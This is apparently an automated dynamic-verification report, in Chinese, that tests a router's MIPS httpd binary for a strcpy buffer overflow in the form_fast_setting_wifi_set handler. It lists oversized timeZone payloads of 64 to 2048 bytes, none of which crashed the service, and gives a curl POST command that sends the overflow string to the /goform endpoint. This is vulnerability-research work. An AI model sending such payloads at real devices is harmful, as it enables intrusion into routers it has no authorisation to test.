# 动态验证（待人工复核）

- 目标：`/home/vboxuser/ac20-rootfs-clean-20261231d/bin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全。

## 链 1 · `form_fast_setting_wifi_set` → strcpy[bof]

- 结论：**未打出崩溃**
- 源：websGetVar(timeZone) · via `v9` · 端点 `fast_setting_wifi_set`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `timeZone` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `timeZone` = `AAAAAAAAAAAAAA…（200B）` | 未崩溃 |  |
| `timeZone` = `AAAAAAAAAAAAAA…（512B）` | 未崩溃 |  |
| `timeZone` = `AAAAAAAAAAAAAA…（1024B）` | 未崩溃 |  |
| `timeZone` = `AAAAAAAAAAAAAA…（2048B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/fast_setting_wifi_set" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "timeZone=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

